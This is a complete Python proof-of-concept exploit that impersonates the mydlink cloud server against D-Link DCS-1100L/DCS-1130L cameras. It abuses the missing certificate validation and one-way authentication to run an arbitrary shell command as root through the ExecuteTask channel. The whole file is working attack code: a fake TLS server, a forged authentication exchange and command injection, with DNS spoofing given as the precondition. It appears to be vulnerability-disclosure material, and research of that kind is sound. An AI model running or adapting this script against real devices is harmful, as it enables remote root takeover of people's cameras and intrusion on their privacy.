#!/usr/bin/env python3
"""PoC: impersonate the mydlink signal server against D-Link DCS-1100L / DCS-1130L
(firmware 1.08.8707).

/opt/signalc connects to signal.mydlink.com:443 and never validates the server
certificate. At the xmessage layer the agent trusts every packet that carries the
device MAC address as "To"; its "authentication" is a one-way challenge that proves
the device to the server, never the server to the device. A machine that can
intercept the connection can therefore act as the cloud and drive the ExecuteTask
application, which passes a string from the packet to popen() as root.

This script plays the signal server with an arbitrary self-signed certificate,
answers the agent's authentication exchange and issues one command. The command
output is returned to this script inside the ACK. The default command is `id`
(read-only); nothing on the device is changed.

Usage:
    poc.py [--bind 0.0.0.0] [--port 443] [--cert cert.pem --key key.pem] [--command 'id']

Precondition: the camera has been set up with a mydlink account (the default
state of a camera that uses the mydlink service). A camera that was never set up
accepts the login but runs no commands.

The camera must resolve signal.mydlink.com to the machine running this script
(for example through a spoofed DNS reply). The default port is the one hard-coded
in the firmware.

Note for emulated targets: the firmware's libcrypto drives the SoC's AES engine
through libaes.so (plaes_*); without that hardware every AES record crashes the
agent, and the 3DES suites did not complete the handshake in the emulator either.
An emulator therefore needs RC4-SHA on both ends: --ciphers 'RC4-SHA:@SECLEVEL=0',
which on OpenSSL 3 additionally requires the legacy provider to be active. The
certificate check does not depend on the cipher.
"""
import argparse
import os
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time

MAGIC = b"\xba\xbe\xfe\xfa"                             # 0xFAFEBEBA, big-endian on the wire
VERSION = 16
TYPE_REQUEST, TYPE_ACK, TYPE_RESPONSE = 0, 1, 2
TAG_FROM, TAG_TO, TAG_APP, TAG_CMD, TAG_OUTPUT = 1, 2, 3, 5, 12
SERVER_ID = "407edfb0-cbd5-4b5b-be63-2b3b632b0cc1"          # cloud address used in From/To
APP_EXECUTE_TASK = "67028270-5107-0358-2462-666989318360"   # runs the tag-5 string with popen()
CHALLENGE = b"\x11\x22\x33\x44"                             # any 4 bytes; the device echoes a digest of them

_lock = threading.Lock()
_hexdump = False


def log(fmt, *args):
    with _lock:
        sys.stdout.write(time.strftime("[%H:%M:%S] ") + (fmt % args if args else fmt) + "\n")
        sys.stdout.flush()


# Wire format (xmessage_serialize in the agent): a 24-byte header - magic, token (4),
# version, type, TID, SEQ (little-endian), status code, time stamp and attribute length
# (big-endian) - followed by attributes: flags (1), tag (1), length (2, big-endian), value.
def attr(tag, value):
    return struct.pack("<BB", 0, tag) + struct.pack(">H", len(value)) + value


def sattr(tag, text):
    return attr(tag, text.encode() + b"\x00")


def pack(mtype, seq, code, attrs, token=b"\x00" * 4, tid=0):
    body = b"".join(attrs)
    return MAGIC + token + struct.pack("<BBHH", VERSION, mtype, tid, seq) + \
        struct.pack(">HII", code, int(time.time()), len(body)) + body


def unpack(data):
    magic, token, version, mtype, tid, seq = struct.unpack("<4s4sBBHH", data[:14])
    code, ts, alen = struct.unpack(">HII", data[14:24])
    attrs, off = [], 24
    while off + 4 <= len(data):
        flags, tag = struct.unpack("<BB", data[off:off + 2])
        length = struct.unpack(">H", data[off + 2:off + 4])[0]
        attrs.append((tag, flags, data[off + 4:off + 4 + length]))
        off += 4 + length
    return dict(magic=magic, token=token, version=version, type=mtype, tid=tid, seq=seq, code=code, ts=ts, attrs=attrs)


def get_str(msg, tag):
    for t, _, value in msg["attrs"]:
        if t == tag:
            return value.split(b"\x00")[0].decode("latin-1")
    return None


def describe(msg):
    names = {TAG_FROM: "from", TAG_TO: "to", TAG_APP: "app"}
    kind = {TYPE_REQUEST: "request", TYPE_ACK: "ACK", TYPE_RESPONSE: "response"}
    parts = ["%s seq=%d code=%d token=%s" % (kind.get(msg["type"], "type %d" % msg["type"]), msg["seq"], msg["code"], msg["token"].hex())]
    for tag, name in names.items():
        value = get_str(msg, tag)
        if value is not None:
            parts.append("%s=%s" % (name, value))
    parts.append("attrs=%s" % [(t, len(v)) for t, _, v in msg["attrs"]])
    return " ".join(parts)


def recv_exact(conn, count):
    buf = b""
    while len(buf) < count:
        chunk = conn.recv(count - len(buf))
        if not chunk:
            raise EOFError("connection closed")
        buf += chunk
    return buf


def recv_msg(conn):
    header = recv_exact(conn, 24)
    if header[:4] != MAGIC:
        raise ValueError("unexpected magic %s" % header[:4].hex())
    alen = struct.unpack(">I", header[20:24])[0]
    msg = header + (recv_exact(conn, alen) if alen else b"")
    if _hexdump:
        log("<- raw (%d bytes): %s", len(msg), msg.hex())
    return msg


def self_signed(dirpath):
    cert, key = os.path.join(dirpath, "cert.pem"), os.path.join(dirpath, "key.pem")
    subprocess.check_call(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-sha1", "-days", "2",
         "-subj", "/CN=signal.mydlink.com", "-keyout", key, "-out", cert],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return cert, key


def handle(conn, addr, command, exit_agent):
    log("TLS session with %s: %s, cipher %s (no CA trusts this certificate)", addr, conn.version(), conn.cipher()[0])
    m1 = unpack(recv_msg(conn))
    log("<- agent: %s", describe(m1))
    mac = get_str(m1, TAG_FROM)
    if not mac:
        raise ValueError("agent did not identify itself")
    # Step 1: status 401 with a challenge -> the device answers with a digest of it (not checked here).
    conn.sendall(pack(TYPE_ACK, m1["seq"], 401, [sattr(TAG_FROM, SERVER_ID), sattr(TAG_TO, mac)], token=CHALLENGE))
    log("-> agent: ACK 401 (challenge)")
    m2 = unpack(recv_msg(conn))
    log("<- agent: %s", describe(m2))
    # Step 2: status 200 -> the agent logs "Auth Success"; tags 16/13/23/32 are the account fields it stores.
    conn.sendall(pack(TYPE_ACK, m2["seq"], 200, [sattr(TAG_FROM, SERVER_ID), sattr(TAG_TO, mac),
                                                 sattr(16, "poc"), sattr(13, "http://portal.invalid/"),
                                                 sattr(23, "poc-access-key"), sattr(32, "203.0.113.1")]))
    log("-> agent: ACK 200 (authenticated)")
    time.sleep(1.0)
    # Step 3: ExecuteTask request; nothing signs it except the destination MAC.
    conn.sendall(pack(TYPE_REQUEST, 1, 0, [sattr(TAG_FROM, SERVER_ID), sattr(TAG_TO, mac),
                                           sattr(TAG_APP, APP_EXECUTE_TASK), sattr(TAG_CMD, command)]))
    log("-> agent: ExecuteTask request, command %r", command)
    got = False
    deadline = time.time() + 30
    while time.time() < deadline:
        msg = unpack(recv_msg(conn))
        if msg["type"] != TYPE_ACK:
            log("<- agent: %s", describe(msg))
            conn.sendall(pack(TYPE_ACK, msg["seq"], 200, [sattr(TAG_FROM, SERVER_ID), sattr(TAG_TO, mac)]))
            continue
        output = get_str(msg, TAG_OUTPUT)
        if output is not None and not got:
            got = True
            log("<- agent: ACK, tag %d (%d bytes) = command output", TAG_OUTPUT, len(output))
            log("---- command output returned by the camera ----\n%s\n-----------------------------------------------", output.rstrip("\n"))
            if exit_agent:
                conn.sendall(pack(TYPE_REQUEST, 2, 0, [sattr(TAG_FROM, SERVER_ID), sattr(TAG_TO, mac),
                                                       sattr(TAG_APP, APP_EXECUTE_TASK), sattr(TAG_CMD, "CMD=EXIT_LOOP")]))
                log("-> agent: ExecuteTask request CMD=EXIT_LOOP")
            return
    log("no command output within 30 s")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--cert")
    ap.add_argument("--key")
    ap.add_argument("--command", default="id", help="shell command for ExecuteTask (default: id)")
    ap.add_argument("--ciphers", default="ALL:!aNULL:!eNULL:@SECLEVEL=0",
                    help="TLS cipher list for the agent's OpenSSL 0.9.8 (see the note on emulated targets)")
    ap.add_argument("--hexdump", action="store_true", help="log every message received from the agent in hex")
    ap.add_argument("--exit", action="store_true",
                    help="after the output, tell the agent to leave its main loop (the firmware's watchdog restarts it)")
    args = ap.parse_args()
    global _hexdump
    _hexdump = args.hexdump

    tmp = None
    if not (args.cert and args.key):
        tmp = tempfile.TemporaryDirectory()
        args.cert, args.key = self_signed(tmp.name)
        log("generated self-signed certificate for signal.mydlink.com (no CA trusts it)")

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1     # the agent ships OpenSSL 0.9.8l: TLS 1.0 only
    ctx.set_ciphers(args.ciphers)
    ctx.load_cert_chain(args.cert, args.key)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.bind, args.port))
    srv.listen(4)
    log("fake signal server listening on %s:%d, waiting for the camera", args.bind, args.port)
    try:
        while True:
            raw, addr = srv.accept()
            try:
                conn = ctx.wrap_socket(raw, server_side=True)
            except ssl.SSLError as exc:
                log("TLS handshake with %s failed: %s", addr, exc)
                raw.close()
                continue
            threading.Thread(target=run, args=(conn, addr, args.command, args.exit), daemon=True).start()
    except KeyboardInterrupt:
        pass


def run(conn, addr, command, exit_agent):
    try:
        handle(conn, addr, command, exit_agent)
    except (EOFError, ValueError, ssl.SSLError, OSError) as exc:
        log("session %s ended: %r", addr, exc)
    finally:
        try:
            conn.close()
        except OSError:
            pass


if __name__ == "__main__":
    main()
